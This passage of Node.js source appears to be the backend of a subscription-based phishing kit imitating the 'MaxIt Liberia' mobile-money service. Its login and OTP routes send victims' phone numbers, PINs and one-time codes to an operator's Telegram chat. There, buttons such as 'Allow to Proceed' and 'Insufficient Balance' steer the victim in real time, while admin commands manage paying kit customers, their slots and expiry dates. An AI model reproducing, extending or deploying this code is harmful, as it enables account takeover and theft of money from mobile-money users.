    } catch (e) {
      lines.push(`❌ Error: ${e.message}`);
    }
    await sendTg(chatId, lines.join('\n'));
    return;
  }

  // ─── /adduser <chatId> <name> [days|permanent] ───
  if (text.startsWith('/adduser ')) {
    const parts = text.slice(9).trim().split(/\s+/);
    if (parts.length < 2) {
      await sendTg(chatId, `Usage: /adduser &lt;chatId&gt; &lt;name&gt; [days|permanent]\n\nExample: <code>/adduser 123456789 John Doe 30</code>`);
      return;
    }
    const newChatId = parts[0];
    let daysOrPerm = parts[parts.length - 1];
    let name, expiresAt;

    if (daysOrPerm === 'permanent' || daysOrPerm === 'perm') {
      name = parts.slice(1, -1).join(' ');
      expiresAt = null;
    } else if (/^\d+$/.test(daysOrPerm) && parts.length > 2) {
      name = parts.slice(1, -1).join(' ');
      expiresAt = addDays(new Date(), parseInt(daysOrPerm));
    } else {
      name = parts.slice(1).join(' ');
      expiresAt = addDays(new Date(), EXPIRY_DAYS);
    }

    if (!name || name.length < 1) {
      await sendTg(chatId, `❌ Name is required.`);
      return;
    }

    for (const u of users.values()) {
      if (String(u.chatId) === String(newChatId)) {
        await sendTg(chatId, `❌ Chat ID <code>${newChatId}</code> already registered as ${sanitize(u.name)} (${u.id})`);
        return;
      }
    }

    const id = genId();
    if (!id) { await sendTg(chatId, `❌ No available slots (max 676).`); return; }

    const u = {
      id, name, chatId: newChatId, source: 'admin',
      logins: new Map(), otps: new Map(), dupeCache: new Map(),
      expiresAt, warned: false, paid: true,
    };
    users.set(id, u);
    sortUsers();
    await saveUserToDB(u);

    const num = decodeId(id);
    let dbStatus = '❌ Not in DB';
    try {
      const doc = await UserModel.findOne({ userId: id });
      if (doc) dbStatus = '✅ Persisted';
    } catch (_) {}

    await sendTg(chatId, [
      `✅ <b>User Added</b>`,
      ``,
      `👤 Name: ${sanitize(name)}`,
      `🔑 Slot: ${id} (#${num})`,
      `🆔 Chat ID: <code>${newChatId}</code>`,
      `📅 Expires: ${expiresAt ? fmtDate(expiresAt) : '♾️ Permanent'}`,
      `🔗 Link: ${userLink(id)}`,
      `💾 ${dbStatus}`,
    ].join('\n'));

    try {
      await sendTg(newChatId, [
        `✅ <b>You have been added to MaxIt Liberia!</b>`,
        ``,
        `👤 Name: ${sanitize(name)}`,
        `🆔 Your Chat ID: <code>${newChatId}</code>`,
        `📅 Expires: ${expiresAt ? fmtDate(expiresAt) : '♾️ Permanent'}`,
        ``,
        `🔗 ${userLinkHidden(id)}`,
      ].join('\n'));
    } catch (_) {}
    return;
  }

  // ─── /assignuser <slot> <chatId> <name> [days|permanent] ───
  if (text.startsWith('/assignuser ')) {
    const parts = text.slice(12).trim().split(/\s+/);
    if (parts.length < 3) {
      await sendTg(chatId, `Usage: /assignuser &lt;slot&gt; &lt;chatId&gt; &lt;name&gt; [days|permanent]\n\nExample: <code>/assignuser ab 123456789 Jane permanent</code>`);
      return;
    }
    const slot = parts[0].toLowerCase();
    const newChatId = parts[1];

    if (!/^[a-z]{2}$/.test(slot)) {
      await sendTg(chatId, `❌ Invalid slot format. Must be 2 lowercase letters (aa-zz).`);
      return;
    }

    if (users.has(slot)) {
      const existing = users.get(slot);
      await sendTg(chatId, `❌ Slot <b>${slot}</b> is already occupied by ${sanitize(existing.name)} (chatId: ${existing.chatId})`);
      return;
    }

    let daysOrPerm = parts[parts.length - 1];
    let name, expiresAt;

    if (daysOrPerm === 'permanent' || daysOrPerm === 'perm') {
      name = parts.slice(2, -1).join(' ');
      expiresAt = null;
    } else if (/^\d+$/.test(daysOrPerm) && parts.length > 3) {
      name = parts.slice(2, -1).join(' ');
      expiresAt = addDays(new Date(), parseInt(daysOrPerm));
    } else {
      name = parts.slice(2).join(' ');
      expiresAt = addDays(new Date(), EXPIRY_DAYS);
    }

    if (!name || name.length < 1) {
      await sendTg(chatId, `❌ Name is required.`);
      return;
    }

    const u = {
      id: slot, name, chatId: newChatId, source: 'admin',
      logins: new Map(), otps: new Map(), dupeCache: new Map(),
      expiresAt, warned: false, paid: true,
    };
    users.set(slot, u);
    sortUsers();
    await saveUserToDB(u);

    const num = decodeId(slot);
    let dbStatus = '❌ Not in DB';
    try {
      const doc = await UserModel.findOne({ userId: slot });
      if (doc) dbStatus = '✅ Persisted';
    } catch (_) {}

    await sendTg(chatId, [
      `✅ <b>User Assigned</b>`,
      ``,
      `👤 Name: ${sanitize(name)}`,
      `🔑 Slot: ${slot} (#${num})`,
      `🆔 Chat ID: <code>${newChatId}</code>`,
      `📅 Expires: ${expiresAt ? fmtDate(expiresAt) : '♾️ Permanent'}`,
      `🔗 Link: ${userLink(slot)}`,
      `💾 ${dbStatus}`,
    ].join('\n'));
    return;
  }

  // ─── /removeuser <id> ───
  if (text.startsWith('/removeuser ')) {
    const id = text.split(' ')[1];
    if (!id) { await sendTg(chatId, `Usage: /removeuser &lt;slot&gt;`); return; }
    const u = users.get(id);
    if (!u) { await sendTg(chatId, `❌ User not found: <code>${sanitize(id)}</code>`); return; }

    const envKey = `USER_${id.toUpperCase()}_ID`;
    if (process.env[envKey]) {
      await sendTg(chatId, `⚠️ <b>${sanitize(u.name)}</b> is an ENV user (${envKey}). Remove from environment variables to delete permanently.`);
      return;
    }

    users.delete(id);
    pendingPayments.delete(String(u.chatId));
    pendingRenewals.delete(String(u.chatId));
    try { await UserModel.deleteOne({ userId: id }); } catch (_) {}

    await sendTg(chatId, `🗑️ Removed <b>${sanitize(u.name)}</b> (${id})`);
    return;
  }

  // ─── /extend <id> <days> ───
  if (text.startsWith('/extend ') && !text.startsWith('/extendall')) {
    const parts = text.split(' ');
    const id = parts[1];
    const days = parseInt(parts[2]);
    if (!id || isNaN(days)) { await sendTg(chatId, `Usage: /extend &lt;slot&gt; &lt;days&gt;`); return; }
    const u = users.get(id);
    if (!u) { await sendTg(chatId, `❌ User not found: <code>${sanitize(id)}</code>`); return; }
    if (!u.expiresAt) { await sendTg(chatId, `♾️ <b>${sanitize(u.name)}</b> is permanent — cannot extend.`); return; }

    const base = isExpired(u.expiresAt) ? new Date() : new Date(u.expiresAt);
    u.expiresAt = addDays(base, days);
    u.warned = false;
    await saveUserToDB(u);

    let dbStatus = '❌ Not in DB';
    try {
      const doc = await UserModel.findOne({ userId: id });
      if (doc) dbStatus = '✅ Persisted';
    } catch (_) {}

    await sendTg(chatId, [
      `✅ <b>Extended</b> — ${sanitize(u.name)}`,
      `📅 New expiry: ${fmtDate(u.expiresAt)} (${daysUntil(u.expiresAt)} days)`,
      `💾 ${dbStatus}`,
    ].join('\n'));
    return;
  }

  // ─── /extendall <days> ───
  if (text.startsWith('/extendall ')) {
    const days = parseInt(text.split(' ')[1]);
    if (isNaN(days)) { await sendTg(chatId, `Usage: /extendall &lt;days&gt;`); return; }

    await sendTg(chatId, `⏳ Extending all users by ${days} days...`);
    let success = 0, failed = 0, skippedPerm = 0;
    for (const u of users.values()) {
      if (!u.expiresAt) { skippedPerm++; continue; }
      try {
        const base = isExpired(u.expiresAt) ? new Date() : new Date(u.expiresAt);
        u.expiresAt = addDays(base, days);
        u.warned = false;
        await saveUserToDB(u);
        success++;
      } catch (_) { failed++; }
    }
    await sendTg(chatId, [
      `✅ <b>Extend All Complete</b>`,
      ``,
      `✅ Extended: ${success}`,
      `❌ Failed: ${failed}`,
      `♾️ Permanent (unaffected): ${skippedPerm}`,
    ].join('\n'));
    return;
  }

  // ─── /reduceall <days> — WARNING step ───
  if (text.startsWith('/reduceall ') && !text.startsWith('/reduceallconfirm')) {
    const days = parseInt(text.split(' ')[1]);
    if (isNaN(days)) { await sendTg(chatId, `Usage: /reduceall &lt;days&gt;`); return; }

    const wouldExpire = [];
    for (const u of users.values()) {
      if (!u.expiresAt) continue;
      const newExp = addDays(new Date(u.expiresAt), -days);
      if (isExpired(newExp)) wouldExpire.push(u);
    }

    const lines = [`⚠️ <b>Reduce All Preview — ${days} days</b>\n`];
    if (wouldExpire.length > 0) {
      lines.push(`❌ <b>${wouldExpire.length} users would expire:</b>`);
      wouldExpire.forEach(u => lines.push(`  • ${sanitize(u.name)} (${u.id})`));
    } else {
      lines.push(`✅ No users would expire.`);
    }
    lines.push(`\nTo proceed: <code>/reduceallconfirm ${days}</code>`);
    await sendTg(chatId, lines.join('\n'));
    return;
  }

  // ─── /reduceallconfirm <days> ───
  if (text.startsWith('/reduceallconfirm ')) {
    const days = parseInt(text.split(' ')[1]);
    if (isNaN(days)) { await sendTg(chatId, `Usage: /reduceallconfirm &lt;days&gt;`); return; }

    let success = 0, failed = 0, skippedPerm = 0, newlyExpired = 0;
    for (const u of users.values()) {
      if (!u.expiresAt) { skippedPerm++; continue; }
      try {
        const wasBefore = !isExpired(u.expiresAt);
        u.expiresAt = addDays(new Date(u.expiresAt), -days);
        const isNowExpired = isExpired(u.expiresAt);
        u.warned = false;
        await saveUserToDB(u);
        success++;
        if (wasBefore && isNowExpired) {
          newlyExpired++;
          try {
            await sendTg(u.chatId, `⚠️ <b>Access Expired</b>\n\nYour access has been reduced. Use /renew to extend.`);
          } catch (_) {}
        }
      } catch (_) { failed++; }
    }
    await sendTg(chatId, [
      `✅ <b>Reduce All Complete</b>`,
      ``,
      `✅ Reduced: ${success}`,
      `❌ Failed: ${failed}`,
      `♾️ Permanent (unaffected): ${skippedPerm}`,
      `⚠️ Newly expired: ${newlyExpired}`,
    ].join('\n'));
    return;
  }

  // ─── /revoke <id> ───
  if (text.startsWith('/revoke ')) {
    const id = text.split(' ')[1];
    if (!id) { await sendTg(chatId, `Usage: /revoke &lt;slot&gt;`); return; }
    const u = users.get(id);
    if (!u) { await sendTg(chatId, `❌ User not found: <code>${sanitize(id)}</code>`); return; }

    u.expiresAt = new Date(Date.now() - 86400000);
    u.warned = false;
    await saveUserToDB(u);

    await sendTg(chatId, `🚫 <b>Revoked</b> — ${sanitize(u.name)} (${id})\nAccess expired immediately.`);

    try {
      await sendTg(u.chatId, `🚫 <b>Access Revoked</b>\n\nYour access has been revoked. Contact admin for details.`);
    } catch (_) {}
    return;
  }

  // ─── /permanent <id> ───
  if (text.startsWith('/permanent ')) {
    const id = text.split(' ')[1];
    if (!id) { await sendTg(chatId, `Usage: /permanent &lt;slot&gt;`); return; }
    const u = users.get(id);
    if (!u) { await sendTg(chatId, `❌ User not found: <code>${sanitize(id)}</code>`); return; }

    u.expiresAt = null;
    u.warned = false;
    await saveUserToDB(u);

    let dbStatus = '❌ Not in DB';
    try {
      const doc = await UserModel.findOne({ userId: id });
      if (doc) dbStatus = '✅ Persisted';
    } catch (_) {}

    await sendTg(chatId, [
      `♾️ <b>Permanent</b> — ${sanitize(u.name)} (${id})`,
      `💾 ${dbStatus}`,
    ].join('\n'));
    return;
  }

  // ─── /broadcast <message> ───
  if (text.startsWith('/broadcast ')) {
    const message = text.slice(11).trim();
    if (!message) { await sendTg(chatId, `Usage: /broadcast &lt;message&gt;`); return; }

    await sendTg(chatId, `📢 Broadcasting to ${users.size} users...`);
    let sent = 0, failed = 0;
    for (const u of users.values()) {
      try {
        await sendTg(u.chatId, `📢 <b>Broadcast</b>\n\n${sanitize(message)}`);
        sent++;
      } catch (_) { failed++; }
    }
    await sendTg(chatId, `📢 <b>Broadcast Complete</b>\n\n✅ Sent: ${sent}\n❌ Failed: ${failed}`);
    return;
  }

  // ─── Unknown admin command ───
  if (text.startsWith('/')) {
    await sendTg(chatId, `❓ Unknown command. Use /adminhelp for available commands.`);
  }
};

// ============================================
// MIDDLEWARE — RESOLVE USER
// ============================================
const resolveUser = (req, res, next) => {
  const { userId } = req.params;
  const user = users.get(userId);
  if (!user) return res.status(404).json({ success: false, message: 'User not found' });
  req.user = user;
  next();
};

// ============================================
// API ROUTES
// ============================================

// ─── Check user status ───
app.post('/api/:userId/check-user-status', resolveUser, (req, res) => {
  const u = req.user;
  res.json({
    success: true,
    hasActiveSession: false,
    userId: u.id,
    name: u.name,
  });
});

// ─── LOGIN ───
app.post('/api/:userId/login', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;

  const { phoneNumber, pin, provider, package: pkg, timestamp } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  const pv = validatePhoneNumber(phoneNumber);
  if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin);
  if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  const requestKey = `login-${phoneNumber}-${pin}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'Login sent (cached)', requiresApproval: true });

  const loginKey = `${phoneNumber}-${pin}`;
  u.logins.set(loginKey, { timestamp: Date.now(), approved: false, rejected: false, expired: false, provider: 'maxit' });

  const message = fmtLoginMessage(u, { phoneNumber, pin, provider, pkg, timestamp: timestamp || Date.now() });

  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Allow to Proceed', callback_data: `login_proceed_${phoneNumber}_${pin}` }],
      [{ text: '❌ Invalid Information', callback_data: `login_invalid_${phoneNumber}_${pin}` }],
    ],
  };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'Login sent — waiting for approval', requiresApproval: true });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ─── CHECK LOGIN APPROVAL ───
app.post('/api/:userId/check-login-approval', resolveUser, (req, res) => {
  const { phoneNumber, pin } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin); if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  const loginKey = `${phoneNumber}-${pin}`;
  const loginData = req.user.logins.get(loginKey);

  if (!loginData) return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for admin' });
  if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, approved: false, rejected: true, expired: true, rejectionReason: 'timeout', message: 'Session expired' });
  if (loginData.approved) return res.json({ success: true, approved: true, rejected: false, expired: false, message: 'Login approved' });
  if (loginData.rejected) return res.json({ success: true, approved: false, rejected: true, expired: false, rejectionReason: loginData.rejectionReason || 'invalid', message: 'Invalid credentials' });
  res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for approval' });
});

// ─── VERIFY OTP ───
app.post('/api/:userId/verify-otp', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;

  const { phoneNumber, otp, provider, package: pkg, timestamp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });

  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const ov = validateOtp(otp); if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });

  const requestKey = `otp-${phoneNumber}-${otp}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'OTP sent (cached)' });

  const otpHash = crypto.createHash('md5').update(otp).digest('hex').substring(0, 8);
  const verificationKey = `${phoneNumber}-${otp}`;
  u.otps.set(verificationKey, { status: 'pending', timestamp: Date.now(), expired: false, otpHash, provider: 'maxit' });

  const message = fmtOtpMessage(u, { phoneNumber, otp, provider, pkg, timestamp: timestamp || Date.now() });

  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Correct (PIN + OTP)', callback_data: `otp_correct_${otpHash}` }],
      [
        { text: '❌ Wrong Code', callback_data: `otp_wrong_${otpHash}` },
        { text: '⚠️ Wrong PIN', callback_data: `otp_wrongpin_${otpHash}` },
      ],
      [{ text: '💰 Insufficient Balance', callback_data: `otp_insufficient_${otpHash}` }],
    ],
  };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'OTP sent successfully' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ─── CHECK OTP STATUS ───
app.post('/api/:userId/check-otp-status', resolveUser, (req, res) => {
  const { phoneNumber, otp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

  const verificationKey = `${phoneNumber}-${otp}`;
  const v = req.user.otps.get(verificationKey);

  if (!v) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
  if (Date.now() - v.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });

  if (v.status === 'approved') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'approved', message: 'Everything correct' });
  }
  if (v.status === 'rejected') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'rejected', message: 'OTP code is wrong' });
  }
  if (v.status === 'wrong_pin') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'wrong_pin', message: 'PIN is wrong' });
  }
  if (v.status === 'insufficient') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'insufficient', message: 'Insufficient balance for selected package' });
  }
  if (v.status === 'timeout') return res.json({ success: true, status: 'timeout', message: 'Session expired' });

  res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
});

// ─── RESEND OTP ───
app.post('/api/:userId/resend-otp', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;
  const { phoneNumber, provider, timestamp } = req.body;
  if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName();
  const emoji = networkEmoji();

  const result = await sendTg(u.chatId,
    `🔄 <b>${sanitize(u.name)} — RESEND REQUEST</b>\n\n${emoji} <b>${net}</b>\n📱 <code>${number}</code>\n⏰ ${fmtDate(timestamp || Date.now())}`
  );
  if (result.success) res.json({ success: true, message: 'Resend notification sent' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ============================================
// EXPIRY CHECK
// ============================================
const runExpiryCheck = async () => {
  const now = Date.now();
  for (const u of users.values()) {
    if (!u.expiresAt) continue;
    const exp = new Date(u.expiresAt).getTime();
    const daysLeft = (exp - now) / (1000 * 60 * 60 * 24);

    if (daysLeft <= 0 && !u.paid) {
      log.info(`User ${u.id} (${u.name}) expired`);
    } else if (daysLeft <= CFG.WARNING_DAYS && !u.warned && bot) {
      u.warned = true;
      await saveUserToDB(u);
      await sendTg(u.chatId,
        `⚠️ <b>Expiry Warning</b>\n\n👤 ${sanitize(u.name)}\n📅 Expires: ${fmtDate(u.expiresAt)}\n💰 Renewal: $${RENEWAL_AMOUNT}`
      );
    }
  }
};

// ─── Health check ───
app.get('/api/health', (req, res) => {
  res.json({ success: true, status: 'ok', users: users.size, timestamp: Date.now() });
});

// ============================================
// 404 / ERROR (MUST come AFTER webhook route)
// ============================================
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found' }));
app.use((err, req, res, next) => { log.error('Error:', err.message); res.status(500).json({ success: false, error: 'Internal error' }); });

// ============================================
// START SERVER
// ============================================
let server;
const startServer = async () => {
  loadEnvUsers();
  await connectDB();
  await loadUsersFromDB();
  sortUsers();
  await loadStateFromDB();

  await new Promise((r) => {
    server = app.listen(PORT, () => {
      console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      console.log(`🇱🇷 MaxIt Liberia — port ${PORT}`);
      console.log(`🤖 Mode: webhook`);
      console.log(`🔗 ${WEBHOOK_URL || '(not set)'}`);
      console.log(`👥 Users: ${users.size}`);
      console.log(`💰 Reg: $${PAYMENT_AMOUNT} | Renew: $${RENEWAL_AMOUNT}`);
      console.log(`📅 ${EXPIRY_DAYS}d | Warn: ${CFG.WARNING_DAYS}d`);
      users.forEach((u) => {
        console.log(`   [${u.id}] ${u.name} (${u.source}) ${u.expiresAt ? fmtDate(u.expiresAt) : 'permanent'}`);
      });
      console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
      r();
    });
  });

  await initBot().catch((e) => log.error('Bot init:', e.message));
  setTimeout(runExpiryCheck, 5000);
  setInterval(runExpiryCheck, CFG.EXPIRY_CHECK_INTERVAL);
};

startServer().catch((e) => { log.error('Fatal:', e.message); process.exit(1); });

const shutdown = async (sig) => {
  shuttingDown = true;
  markShutdown();
  log.info(`${sig} — shutting down...`);
  if (server) server.close();
  if (bot) {
    if (sig === 'SIGINT') { try { await bot.deleteWebHook(); } catch (_) {} }
    clearBotListeners();
    bot = null;
  }
  if (sig === 'SIGINT') { try { require('mongoose').connection.close(); } catch (_) {} }
  process.exit(0);
};

process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('uncaughtException', (e) => log.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => log.error('Unhandled:', r));
